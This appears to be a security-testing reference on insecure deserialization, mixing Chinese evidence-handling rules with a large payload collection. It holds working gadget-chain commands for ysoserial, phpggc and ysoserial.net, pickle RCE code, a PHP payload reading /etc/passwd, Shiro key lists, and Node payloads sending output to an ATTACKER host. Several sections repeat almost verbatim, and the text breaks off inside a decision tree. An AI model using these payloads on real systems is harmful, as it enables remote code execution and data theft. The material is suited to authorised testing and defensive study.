> LANSU 参考资料：原技术文档经链接适配。旧工具名、端口、目录、账本命令和永久策略不是当前宿主能力或授权；执行以 research-workflow 和 native-tools.md 为准。不要直接运行旧示例。

# deserialization

# Insecure Deserialization

## 0. 高影响链入口与证据边界

信息泄露、异常响应、备份或正常业务返回对象时，按 [high-impact-chain-review.md](../../../rules/high-impact-chain-review.md) 先分析可能达到的最高影响，再选择能改变判断的补证。响应输出中出现序列化形态只证明一条格式线索；需要另证攻击者可控数据进入真正的服务端反序列化消费者。类型实例化、危险方法调用、越界能力和 RCE 是不同结论，不靠 blob、类名、版本或一次回连跨级。

**分析顺序：** 原始材料与来源方向 → 有界静态解码层 → serializer/协议、type/class 与版本依据 → 正常请求中返回值的回流 → 字节/字段可控范围 → 签名/加密/MAC/allowlist/对象权限 → 服务端或 worker consumer → 实际触发与结果。回流可能经请求参数、Cookie/session、隐藏状态、导入/恢复、缓存或 queue/job；也可能只是服务端引用 ID，或只做输出展示。每跳分别注明事实、推测、未知与证据引用，不根据产品名字填满攻击链。

正常/等价基线需明确身份、对象、编码/信封和业务状态；校验签名与加密是否属于这条通道、是否在对象构造前拒绝，实际可加载类型、filter/binder、依赖补丁、运行权限及触发条件是否满足。缺钥匙、类或消费证据时，保留该分支 blocked/pending 与具体恢复条件，继续其它有依据的链。验证沿当前任务授权、受控对象、可归因观测及恢复要求执行，工具与动作由当前证据缺口决定，是否形成 RCE 按实际证据判断。

源码/等价静态证据可确认对应输入流、调用图或根因，黑盒分支仍单列实际输入可控性、部署配置和终态证据；两条路径按各自验证层推进。静态 consumer 成立、动态尚未触发和 RCE 候选可以并存，候选影响不合并成已有直接泄露的 reproduced finding。

本篇后续 gadget/版本/命令示例保留作历史技术索引，不能读成本站必试列表、通用兼容性证明或自动升级路径。应用版本、依赖版本、补丁、JDK/运行时、模块限制和对象过滤均以实际来源与目标配置核对；未知版本不靠“常见”推定。

**静态识别仅处理数据：** Base64/URL 解码、有限解压、magic/结构/字符串与 opcode 检查不能执行样本。禁止在本机对不可信输入运行 `pickle.loads/load`、PHP `unserialize`、Java `ObjectInputStream.readObject`、Ruby `Marshal.load`/不安全 YAML 构造、`eval/exec` 或样本脚本；不加载样本指定类/模块或网络资源。Python 官方区分 [pickle 的执行风险](https://docs.python.org/3/library/pickle.html) 与 [不执行 pickle bytecode 的 pickletools 检查](https://docs.python.org/3/library/pickletools.html)。静态解析同样设大小、耗时、深度上限并保护敏感字段，不把“能解码”当可利用。

用户提及的公众号案例没有原始证据时，只作为“泄露输出可能回流消费者”的历史提示；不补造语言/serializer/依赖或验证结果，不推广为公众号必有此链或微信平台漏洞。

## 1. TRAFFIC FINGERPRINTING — IS IT DESERIALIZATION?

以下前缀、Content-Type 与字段名只供候选识别。区分请求/响应方向，并核实际解码层和结构；普通 JSON、Base64 或名称相似不等于可控对象反序列化。

### Java Serialized Objects

| Indicator | Where to Look |
|---|---|
| Hex `ac ed 00 05` | Raw binary in request/response body, cookies, POST params |
| Base64 `rO0AB` | Cookies (`rememberMe`), hidden form fields, JWT claims |
| `Content-Type: application/x-java-serialized-object` | HTTP headers |
| T3/IIOP protocol traffic | WebLogic ports (7001, 7002) |

### PHP Serialized Objects

| Indicator | Where to Look |
|---|---|
| `O:NUMBER:"ClassName"` pattern | POST body, cookies, session files |
| `a:NUMBER:{` (array) | Same locations |
| `phar://` URI usage | File operations accepting user-controlled paths |

### Python Pickle

| Indicator | Where to Look |
|---|---|
| Hex `80 03` or `80 04` (protocol 3/4) | Binary data in requests, message queues |
| 已静态确认 pickle 结构的编码字节；Base64 blob 本身格式未知 | API params, cookies, Redis values |
| `pickle.loads` / `pickle.load` in source | Code review / whitebox |

---

## 2. JAVA — GADGET CHAINS AND TOOLS

### ysoserial — Primary Tool

```bash
# Generate payload (example: CommonsCollections1 chain with command)
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned" > payload.bin

# Base64-encode for HTTP transport
java -jar ysoserial.jar CommonsCollections1 "id" | base64 -w0

# Historical chain names; select only after verifying actual dependencies and consumer:
# CommonsCollections1-7  — Apache Commons Collections 3.x / 4.x
# Spring1, Spring2       — Spring Framework
# Groovy1               — Groovy
# Hibernate1            — Hibernate
# JBossInterceptors1    — JBoss
# Jdk7u21               — JDK 7u21 (no extra dependency)
# URLDNS                — potential DNS observation; filter, runtime and egress dependent; not RCE
```

### URLDNS — 有条件的 DNS 观察线索

URLDNS 的目标行为是反序列化对象过程中的 URL 解析；过滤器、运行时与出口条件可能阻止它，观察本身不是通用 RCE 证明。下面保留历史生成器语法，不作为当前目标的自动发送动作；源实现见 [ysoserial URLDNS](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java)。

```bash
java -jar ysoserial.jar URLDNS "http://UNIQUE_TOKEN.burpcollaborator.net" > probe.bin
```

单次 DNS 命中先记可归因网络观察：排除研究者本机生成/预览、浏览器、代理扫描、URL 校验/安全扫描和缓存；结合正常/对照及实际 consumer 证据后，才限定到对应服务端触发阶段。DNS 不单独确认危险对象反序列化，更不证明 RCE。未命中也可能是出口/缓存/过滤或未触发，不能反证所有链；下一步由当前证据缺口决定，不自动“升级到 RCE 链”。

### Commons Collections — The Classic Chain

Commons Collections 是历史 gadget 来源之一。仅 classpath 有 3.x 或代码调用 `readObject()` 不足以判定某条链可利用；核具体版本/补丁、类加载与过滤策略、对象可控性和触发方法。参考 [Apache Commons Collections 安全说明](https://commons.apache.org/proper/commons-collections/security.html)，库名和历史版本区间只指导补证。

历史链中出现的 `InvokerTransformer`、`ChainedTransformer`、`TransformedMap` 可作为调用图线索；是否能从当前输入走到危险 sink 需实际依赖、触发和安全检查证据，不能按类名拼成本站已成立执行链。

### Apache Shiro — rememberMe Deserialization

某些 Shiro rememberMe 历史配置涉及加密的序列化状态；实际版本、cookie manager、算法/密钥、完整性和类型过滤须逐项确认，不把 cookie 名或 `deleteMe` 当对应漏洞版本。

```text
Historical candidate key strings (verify advisory, deployment and actual key source):
kPH+bIxk5D2deZiIxcaaaA==          # historical reference, not proof of this deployment's key
wGJlpLanyXlVB1LUUWolBg==          # historical candidate, not a universal default
4AvVhmFLUs0KTA3Kprsdag==
Z3VucwAAAAAAAAAAAAAAAA==
```

**Attack flow**:
1. Detect: response sets `rememberMe=deleteMe` cookie on invalid session
2. 核正常状态格式、版本与实际可控入口，再确认依赖和可加载类型；不按“广泛兼容”盲选链
3. 核此通道实际加密/完整性与密钥来源，确认能构造被接受的数据，而非只有候选字符串
4. 静态/受控证据定位解密、类型过滤、对象恢复的先后与触发
5. 只有链路和实际新增能力分别举证后才给对应影响结论；返回 cookie 或解密成功不证明 RCE

**DNS 观察**：沿上节来源归因、对照和 consumer 要求记录；不以回连替代类型恢复或 RCE 证据，不根据 key 列表自动重放现有用户会话。

**其它候选条件**：随机密钥不证明其它组件无缺陷，也不意味自动存在 padding oracle；具体公告、配置、响应可观测性及利用前提需单独核证。

### WebLogic Deserialization

Multiple vectors:
- **T3 protocol** (port 7001): direct serialized object injection
- **XMLDecoder** (CVE-2017-10271): XML-based deserialization via `/wls-wsat/CoordinatorPortType`
- **IIOP protocol**: alternative to T3

```bash
# T3 probe — check if T3 is exposed:
nmap -sV -p 7001 TARGET
# Look for: "T3" or "WebLogic" in service banner
```

### Java RMI Registry

RMI Registry (port 1099) accepts serialized objects by design:

```bash
# ysoserial exploit module for RMI:
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit TARGET 1099 CommonsCollections1 "id"

# Requires: vulnerable library on target's classpath
# Historical runtime constraints require vendor/build, filtering and classpath evidence; version alone is insufficient
```

### JDK Version Constraints

| 待核运行条件 | 对判断的作用 |
|---|---|
| 厂商、准确 build、补丁与相关 codebase 配置 | 历史 RMI/LDAP 默认值不可代替当前来源；协议可达、远程类加载与本地对象恢复分别核证 |
| 实际序列化过滤器、模块/类加载限制 | 有运行时支持不等于已配置，有库类也不等于允许恢复 |
| 本地依赖、触发方法与执行身份 | 禁止远程类加载不直接证明其它本地链成立，也不反证所有对象攻击面 |

---

## 3. PHP — unserialize AND PHAR

### Magic Method Chain

PHP 对象恢复与后续使用可能触发不同魔术方法；以下是调用阶段索引，不是每个对象依次调用的固定流程：

```
__wakeup()/__unserialize() → object restoration hooks, depending on class/runtime
__destruct() → called when object is garbage-collected
__toString() → called when object is used as string
__call()     → called for inaccessible methods
```

**Attack**: craft a serialized object whose `__destruct()` or `__wakeup()` triggers dangerous operations (file write, SQL query, command execution, SSRF).

### Serialized Object Format

```php
O:8:"ClassName":2:{s:4:"prop";s:5:"value";s:4:"cmd";s:2:"id";}
// O:LENGTH:"CLASS":PROP_COUNT:{PROPERTIES}
```

### phpMyAdmin Configuration Injection (Real-World Case)

phpMyAdmin `PMA_Config` class reads arbitrary files via `source` property:

```text
action=test&configuration=O:10:"PMA_Config":1:{s:6:"source";s:11:"/etc/passwd";}
```

### PHPGGC — PHP Gadget Chain Generator

```bash
# List available chains:
phpggc -l

# Generate payload (example: Laravel RCE):
phpggc Laravel/RCE1 system id

# Common chains:
# Laravel/RCE1-10
# Symfony/RCE1-4
# Guzzle/RCE1
# Monolog/RCE1-2
# WordPress/RCE1
# Slim/RCE1
```

### Phar Deserialization

Phar 可携带序列化 metadata，历史 PHP 版本的某些流包装访问曾涉及自动 metadata 恢复。[PHP 8.0 迁移说明](https://www.php.net/manual/en/migration80.incompatible.php#migration80.incompatible.phar) 明确停止自动反序列化 metadata；不能把任何 `phar://` 文件操作或上传图片一律认成对象恢复/RCE。核实际版本、metadata 读取调用、类型约束、可控归档与消费者触发。

**历史文件调用线索**（不保证当前版本会恢复 metadata）：
```
file_exists()    file_get_contents()    fopen()
is_file()        is_dir()               copy()
filesize()       filetype()             stat()
include()        require()              getimagesize()
```

**Attack flow**:
1. Upload a valid file (e.g., JPEG with phar polyglot)
2. Trigger file operation: `file_exists("phar://uploads/avatar.jpg")`
3. 核实际 metadata 恢复和调用图；只有消费者、依赖、过滤与触发证据满足后才能分析执行假设

```bash
# Generate phar with PHPGGC:
phpggc -p phar -o exploit.phar Monolog/RCE1 system id
```

---

## 4. PYTHON — PICKLE

### __reduce__ Method

`__reduce__()` 通常在序列化时提供重建信息；反序列化读取流中的重建指令并可能调用其中指定的 callable/状态恢复方法。不能把机制写成 `loads()` 必然调用原对象的 `__reduce__()`。[Python pickle 文档](https://docs.python.org/3/library/pickle.html#object.__reduce__) 给出该接口的语义；下方历史生成示例不能用于打开不可信样本。

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ("id",))

payload = pickle.dumps(Exploit())
# Send payload to target that calls pickle.loads()
```

### Analyzing Pickle Opcodes

```python
import pickletools
pickletools.dis(payload)
# Shows opcodes: GLOBAL, REDUCE, etc.
# Look for GLOBAL referencing dangerous modules (os, subprocess, builtins)
```

### Common Python Deserialization Sinks

```python
pickle.loads(user_data)
pickle.load(file_handle)
yaml.load(data)           # PyYAML without Loader=SafeLoader
jsonpickle.decode(data)
shelve.open(path)
```

### Defensive Bypass: RestrictedUnpickler

Even when `RestrictedUnpickler.find_class` is used, check if the whitelist is too broad:

```python
class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins" and name in safe_builtins:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(f"forbidden: {module}.{name}")
```

allowlist 含 `eval`、`exec`、`__import__` 等能力时应复审允许类型/调用图与可控参数；实际 consumer、完整性和触发仍需核证，不能只见名称就声称已执行。

---

## 5. DETECTION METHODOLOGY

```
发现请求/响应/Cookie/文件/queue中的编码对象？
├── 保留来源方向与原始证据，仅静态识别解码层和协议/type/class
├── 响应输出？追正常业务中回流的位置；没有回流不假造服务端输入
├── 可控输入？核字段/字节、签名/MAC/加密、对象/身份及类型限制
├── 确认实际服务端/worker解析调用、依赖/补丁/权限与触发
├── 有正常/等价基线和具体边界假设？选择最小受控取证/对照
│   └── 分别记录对象恢复、网络访问、越界能力、执行效果及归因
└── 不确定？回源码/实际调用点/合法请求补关键未知；保留blocked与下一步
    不按blob或产品名试遍语言/gadget，不把DNS命中自动升级RCE
```

---

## 6. DEFENSE AWARENESS

| Language | Mitigation |
|---|---|
| Java | JEP 290 deserialization filters; whitelist allowed classes; avoid `ObjectInputStream` on untrusted data; use JSON/Protobuf instead |
| PHP | Avoid `unserialize()` on user input; use `json_decode()` instead; block `phar://` in file operations |
| Python | Use `pickle` only for trusted data; use `json` for external input; PyYAML: always use `yaml.safe_load()` |

---

## 7. QUICK REFERENCE — KEY PAYLOADS

```text
# Java — historical URLDNS generation; observation requires attribution and consumer evidence
java -jar ysoserial.jar URLDNS "http://TOKEN.collab.net"

# Java — RCE via CommonsCollections
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned"

# PHP — Laravel RCE
phpggc Laravel/RCE1 system "id"

# PHP — Phar polyglot
phpggc -p phar -o exploit.phar Monolog/RCE1 system "id"

# Python — Pickle RCE
python3 -c "import pickle,os;print(pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('id',))})()).hex())"

# Shiro default key test
rememberMe=<AES-CBC(key=kPH+bIxk5D2deZiIxcaaaA==, payload=ysoserial_output)>
```

---

## 8. RUBY DESERIALIZATION

### Ruby Marshal

- `Marshal.load` 处理不可信数据是危险消费者线索；具体 RCE 仍核可加载类、gadget 触发与实际效果
- Fingerprint: binary data, no common text header
- Gadget chains exist for various Ruby versions
- hex 解码只作静态格式检查，不能对不可信样本调用 `Marshal.load` 来“验证格式”

### Ruby YAML (YAML.load)

- 核实际 Psych 版本、调用入口和 permitted_classes；`YAML.load` 不在所有版本中使用不安全对象构造
- `Gem::Requirement`、`Gem::Installer` 等下列历史样例需匹配 Ruby/Psych/RubyGems 及依赖实现，不能只由主版本推定成功
- 从源码/版本化依赖确认对象构造，禁止在本机用 `YAML.load` 打开不可信样本做格式验证
- Payload template:

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  type: :runtime
  specs:
    - !ruby/object:Gem::StubSpecification
      loaded_from: "|id"
```

- `safe_load` 的默认限制有助于阻止任意类恢复；允许类型、aliases、自定义钩子与后续消费者仍需审查，不能由函数名给整个流程安全结论

---

## 9. .NET DESERIALIZATION

- **Traffic fingerprint**:
  - BinaryFormatter: hex `AAEAAD` (base64 `AAEAAAD/////`)
  - ViewState: hex `FF01` or `/w` prefix
  - JSON.NET: `$type` property in JSON
- **BinaryFormatter** (most dangerous, deprecated in .NET 5+): arbitrary type instantiation
- **XmlSerializer**: `ObjectDataProvider` + `XamlReader` chain for command execution

  ```xml
  <root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:od="http://schemas.microsoft.com/powershell/2004/04" type="System.Windows.Data.ObjectDataProvider">
    <od:MethodName>Start</od:MethodName>
    <od:MethodParameters><sys:String>cmd</sys:String><sys:String>/c calc</sys:String></od:MethodParameters>
    <od:ObjectInstance xsi:type="System.Diagnostics.Process"/>
  </root>
  ```

- **NetDataContractSerializer**: similar to BinaryFormatter, full type info in XML
- **LosFormatter**: used in ViewState, deserializes to `ObjectStateFormatter`
- **JSON.NET**: `$type` property enables type control → `ObjectDataProvider` + `ExpandedWrapper` chains

  ```json
  {"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList","$values":["cmd","/c calc"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
  ```

- **Tool**: `ysoserial.net` — generate payloads for all .NET formatters

  ```text
  ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64
  ysoserial.exe -f Json.Net -g ObjectDataProvider -c "calc"
  ```

- **POP gadgets**: `ObjectDataProvider`, `ExpandedWrapper`, `AssemblyInstaller.set_Path`

---

## 10. NODE.JS DESERIALIZATION

- **node-serialize**: `unserialize()` with IIFE (Immediately Invoked Function Expression)
  - Payload marker: `_$$ND_FUNC$$_`
  - Add `()` at end to auto-execute:

  ```json
  {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('COMMAND')}()"}
  ```

- **funcster**: `__js_function` property → `constructor.constructor` to access `process`

  ```json
  {"__js_function":"function(){return global.process.mainModule.require('child_process').execSync('id').toString()}"}
  ```

- **cryo**: similar to funcster, serializes JS objects with function support

---

## RUBY DESERIALIZATION

### Marshal (Binary Format)
```ruby
# Ruby's Marshal.load is equivalent to Java's ObjectInputStream
# marshal_load hooks are analysis candidates; a usable gadget requires reachable dangerous behavior

# Detection: binary data starting with \x04\x08
# Or hex: 0408

# PoC gadget (requires vulnerable class in scope):
payload = "\x04\x08..." # historical chain placeholder, not a complete object stream
Marshal.load(payload)    # dangerous consumer reference; never run on an untrusted sample for format identification
```

### YAML.load — 核具体 Psych 行为与允许类型
```ruby
# Historical unsafe-loader examples; actual YAML.load behavior depends on Psych and permitted classes

# Ruby <= 2.7.2 — Gem::Requirement chain:
# Triggers via !ruby/object constructor
---
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::Source
      current_fetch_uri: !ruby/object:URI::Generic
        path: "| id"

# Ruby 2.x–3.x — Gem::Installer chain:
# Uses Gem::Installer → Gem::StubSpecification → Kernel#system
---
!ruby/hash:Gem::Installer
i: x
!ruby/hash:Gem::SpecFetcher
i: y
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: id    # <-- command to execute
      method_id: :resolve

# Safe alternative: YAML.safe_load (whitelist of allowed types)
```

### Tools
- `elttam/ruby-deserialization` — Ruby gadget chain generator
- `frohoff/ysoserial` inspiration → check Ruby-specific forks

---

## .NET DESERIALIZATION

### Traffic Fingerprinting

| Indicator | Serializer |
|---|---|
| Hex `00 01 00 00 00` / Base64 `AAEAAD` | BinaryFormatter |
| Hex `FF 01` / Base64 `/w` | DataContractSerializer |
| ViewState starts with `__VIEWSTATE` | LosFormatter / ObjectStateFormatter |
| JSON with `$type` property | JSON.NET (Newtonsoft) TypeNameHandling |
| XML with `<ObjectDataProvider>` | XmlSerializer / NetDataContractSerializer |

### BinaryFormatter / LosFormatter
```
# Most dangerous — arbitrary type instantiation
# Tool: ysoserial.net

ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "calc.exe" -o base64
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "cmd /c whoami > C:\\out.txt" -o base64

# LosFormatter wraps BinaryFormatter — same gadgets work
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "calc.exe" -o base64
```

### XmlSerializer + ObjectDataProvider
```xml
<root>
  <ObjectDataProvider MethodName="Start" xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation">
    <ObjectDataProvider.MethodParameters>
      <sys:String xmlns:sys="clr-namespace:System;assembly=mscorlib">cmd.exe</sys:String>
      <sys:String xmlns:sys="clr-namespace:System;assembly=mscorlib">/c whoami</sys:String>
    </ObjectDataProvider.MethodParameters>
    <ObjectDataProvider.ObjectInstance>
      <ProcessStartInfo xmlns="clr-namespace:System.Diagnostics;assembly=System">
        <ProcessStartInfo.FileName>cmd.exe</ProcessStartInfo.FileName>
        <ProcessStartInfo.Arguments>/c whoami</ProcessStartInfo.Arguments>
      </ProcessStartInfo>
    </ObjectDataProvider.ObjectInstance>
  </ObjectDataProvider>
</root>
```

### JSON.NET with TypeNameHandling
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c whoami"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System"
  }
}
```
Vulnerable when `TypeNameHandling` is set to `Auto`, `Objects`, `Arrays`, or `All`.

### Tools
- `pwntester/ysoserial.net` — primary .NET deserialization payload generator
- Gadget chains: TypeConfuseDelegate, TextFormattingRunProperties, PSObject, ActivitySurrogateSelectorFromFile

---

## NODE.JS DESERIALIZATION

### node-serialize (IIFE Pattern)
```javascript
// node-serialize uses eval() internally
// Payload uses _$$ND_FUNC$$_ marker + IIFE:

var payload = '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\',function(error,stdout,stderr){console.log(stdout)});}()"}';

// The trailing () makes it an Immediately Invoked Function Expression
// When unserialize() processes this, it executes the function

// Full HTTP exploit (in cookie or body):
{"username":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://ATTACKER/?x=$(id|base64)',function(e,o,s){});}()","email":"test@test.com"}
```

### funcster
```javascript
// funcster deserializes functions via constructor.constructor pattern:
{"__js_function":"function(){var net=this.constructor.constructor('return require')()('child_process');return net.execSync('id').toString();}"}
```

### PHP create_function + Deserialization Combo
```php
// When a PHP class uses create_function in __destruct or __wakeup:
// Serialize an object where:
$a = "create_function";
$b = ";}system('id');/*";
// The lambda body becomes: function(){ ;}system('id');/* }
// Closing the original function body and injecting a command

// In serialized form, private properties need \0ClassName\0 prefix:
O:7:"Noteasy":2:{s:19:"\0Noteasy\0method_name";s:15:"create_function";s:14:"\0Noteasy\0args";s:21:";}system('id');/*";}
```

---

## 11. RUBY DESERIALIZATION

### Marshal
```ruby
# Ruby's native serialization. Dangerous when deserializing untrusted data.
# Detection: Binary data starting with \x04\x08

# Historical consumer illustration, not a local identification command:
payload = ["040802"].pack("H*")  # Prefix bytes alone do not establish a valid object or gadget
Marshal.load(payload)
```

### YAML (CVE-rich surface)
```ruby
# Review the actual unsafe object constructor; YAML.load is not universally equivalent to eval
# Safe alternative: YAML.safe_load

# Ruby <= 2.7.2: Gem::Requirement chain
--- !ruby/object:Gem::Requirement
requirements:
  - !ruby/object:Gem::DependencyList
    specs:
    - !ruby/object:Gem::Source
      uri: "| id"

# Ruby 2.x-3.x: Gem::Installer chain (more complex)
# Triggers: git_set → Kernel#system
--- !ruby/object:Gem::Installer
i: x
# (Full chain available in ysoserial-ruby / blind-ruby-deserialization)

# Historical network-behavior candidate; no universal detection, DNS alone does not prove deserialization
--- !ruby/object:Gem::Fetcher
uri: http://BURP_COLLAB/
```

**Tools**: `elttam/ruby-deserialization`, `mbechler/ysoserial` (Ruby variant)

---

## 12. .NET DESERIALIZATION

### Fingerprinting
| Magic Bytes | Format |
|---|---|
| `AAEAAD` (base64) / `00 01 00 00 00` (hex) | BinaryFormatter |
| `FF 01` or `/w` (base64) | ViewState (ObjectStateFormatter) |
| `<` (XML opening) | XmlSerializer / DataContractSerializer |
| JSON with `$type` key | JSON.NET (TypeNameHandling enabled) |

### BinaryFormatter (most dangerous)
```
# Always dangerous when deserializing untrusted data
# Tool: ysoserial.net
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "whoami" -o base64
ysoserial.exe -f BinaryFormatter -g WindowsIdentity -c "calc" -o raw
```

### ViewState (ASP.NET)
```
# If __VIEWSTATE is not MAC-protected (enableViewStateMac=false):
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --validationalg="SHA1" --validationkey="KNOWN_KEY"

# Leak machineKey from web.config (via LFI/backup) → forge ViewState
```

### XmlSerializer + ObjectDataProvider
```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" 
      xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <ObjectDataProvider MethodName="Start">
    <ObjectInstance xsi:type="Process">
      <StartInfo>
        <FileName>cmd.exe</FileName>
        <Arguments>/c whoami</Arguments>
      </StartInfo>
    </ObjectInstance>
  </ObjectDataProvider>
</root>
```

### JSON.NET ($type abuse)
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd.exe",
      "Arguments": "/c whoami"
    }
  }
}
```
Vulnerable when `TypeNameHandling != None` in JSON deserialization settings.

### Tools
- `pwntester/ysoserial.net` — primary .NET gadget chain generator
- `NotSoSecure/Blacklist3r` — decrypt/forge ViewState with known machineKey

---

## 13. NODE.JS DESERIALIZATION

### node-serialize (IIFE injection)
```javascript
// Vulnerable pattern:
var serialize = require('node-serialize');
var obj = serialize.unserialize(userInput);

// Payload: IIFE (Immediately Invoked Function Expression)
// The _$$ND_FUNC$$_ prefix signals a serialized function
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(error,stdout,stderr){console.log(stdout)})}()"}

// Key: the () at the end causes immediate execution upon deserialization
```

### funcster
```javascript
// Vulnerable: funcster.deepDeserialize(userInput)
// Payload uses __js_function to inject via constructor chain:
{"__js_function":"function(){var net=this.constructor.constructor('return this')().process.mainModule.require('child_process');return net.execSync('id').toString()}()"}
```

### PHP create_function + Deserialization Combo
```php
// When create_function is available and object is deserialized:
// Payload creates lambda with injected code:
$a = "create_function";
$b = ";}system('id');/*";
// The lambda body becomes: function anonymous() { ;}system('id');/* }
// Effective: close original body, inject command, comment out rest

// In serialized form (with private property \0ClassName\0):
O:8:"ClassName":2:{s:13:"\0ClassName\0func";s:15:"create_function";s:12:"\0ClassName\0arg";s:18:";}system('id');/*";}
```


---


## 附件：JAVA_GADGET_CHAINS

# Java Gadget Chains & Cross-Language Deserialization Deep Dive


## 1. JAVA GADGET CHAIN VERSION COMPATIBILITY MATRIX

本表保留历史样例的依赖/版本索引，不是当前目标可利用性矩阵。每条范围需回上游实现、公告或实际依赖源核对；厂商补丁、序列化 filter、模块访问、目标类型和业务触发均可能改变结论，不能用“常见部署”补缺失版本。

### 1.1 CommonsCollections Chains

| Chain | Library | Version Range | JDK Constraint | Execution Type |
|---|---|---|---|---|
| **CC1** | Commons Collections 3.x | 3.0–3.2.1 | JDK < 8u72 (InvokerTransformer filter) | `Runtime.exec()` |
| **CC2** | Commons Collections 4.x | 4.0 | 核运行时、模块/类型过滤与 `TemplatesImpl` 条件 | Bytecode execution |
| **CC3** | Commons Collections 3.x | 3.0–3.2.1 | JDK < 8u72 | `TemplatesImpl` (bytecode) |
| **CC4** | Commons Collections 4.x | 4.0 | 核运行时、模块/类型过滤与触发 | `TemplatesImpl` |
| **CC5** | Commons Collections 3.x | 3.0–3.2.1 | 核对应实现/过滤和实际类加载，不能仅按 JDK ≥ 8 判可用 | `Runtime.exec()` via `TiedMapEntry` |
| **CC6** | Commons Collections 3.x | 3.1–3.2.1 | 核 JDK build、模块/类型过滤与实际依赖 | `Runtime.exec()` via `HashSet` trigger |
| **CC7** | Commons Collections 3.x | 3.1–3.2.1 | 核 JDK build、模块/类型过滤与实际依赖 | `Runtime.exec()` via `Hashtable` |

**选择依据**：从已确认消费者及其依赖/过滤条件定位可达调用图；没有固定的 CC6→CC7→CC5 顺序，也没有免运行时条件的“广泛兼容”结论。

### 1.2 CommonsBeanutils Chains

| Chain | Library | Version Range | Notes |
|---|---|---|---|
| **CB1** | Commons BeanUtils 1.x + Commons Collections 3.x | BU 1.6.1–1.9.4, CC ≤ 3.2.1 | `PropertyUtils.getProperty` → `TemplatesImpl` |
| **CB1 (no-CC)** | Commons BeanUtils 1.x only | BU 1.8.3–1.9.4 | Requires `commons-logging`; no CC dependency |

### 1.3 Spring Framework Chains

| Chain | Library | Version Range | Notes |
|---|---|---|---|
| **Spring1** | Spring Core + Spring Beans | 4.1.4 (known), varies | `MethodInvokeTypeProvider` → `TemplatesImpl` |
| **Spring2** | Spring Core | 4.1.4 | `ObjectFactoryDelegatingInvocationHandler` |

### 1.4 JDK-Only Chains (No External Dependencies)

| Chain | JDK Version | Notes |
|---|---|---|
| **Jdk7u21** | JDK 7u21 | `AnnotationInvocationHandler` + `TemplatesImpl`; patched in 7u25 |
| **JRMPClient** | 核实际实现/过滤与网络出口 | 历史 JRMP 网络调用线索；不直接证明 RCE 或下游链成立 |
| **JRMPListener** | 核实际实现/过滤与运行权限 | 历史监听行为线索；不是所有运行时都可达 |
| **URLDNS** | 核实际实现/过滤与DNS条件 | DNS 观察需归因和 consumer 证据；不单独确认反序列化或 RCE |

### 1.5 Other Notable Chains

| Chain | Library | Notes |
|---|---|---|
| **Groovy1** | Groovy 1.7–2.4 | `MethodClosure` + `ConvertedClosure` |
| **Hibernate1** | Hibernate 5.x (with `javassist` or `cglib`) | `BasicLazyInitializer` → `TemplatesImpl` |
| **Hibernate2** | Hibernate 5.x | Via `AbstractComponentTuplizer` |
| **JBossInterceptors1** | JBoss Interceptors + weld-core | Rarely seen in modern apps |
| **Myfaces1** | Apache MyFaces 1.x | `ViewState` deserialization |
| **Myfaces2** | Apache MyFaces 2.x | `ViewState` deserialization |
| **ROME** | ROME 1.0 | `ObjectBean` → `EqualsBean` → `ToStringBean` |
| **Vaadin1** | Vaadin framework | `PropertysetItem` chain |
| **Wicket1** | Apache Wicket | Requires specific classpath setup |
| **C3P0** | C3P0 connection pool | `PoolBackedDataSource` → JNDI or URL classloading |
| **Clojure** | Clojure runtime | `core$fn` → arbitrary function execution |
| **BeanShell1** | BeanShell 2.x | `XThis` + `Interpreter.eval()` |
| **Jython1** | Jython | `PyFunction` → arbitrary Python execution in JVM |
| **MozillaRhino1/2** | Mozilla Rhino JS engine | `NativeJavaObject` chains |

### 1.6 Chain Selection Decision Tree

```
从源码、pom/依赖锁、MANIFEST或可靠错误线索确认实际依赖及消费者：
├── Commons Collections 3.x on classpath?
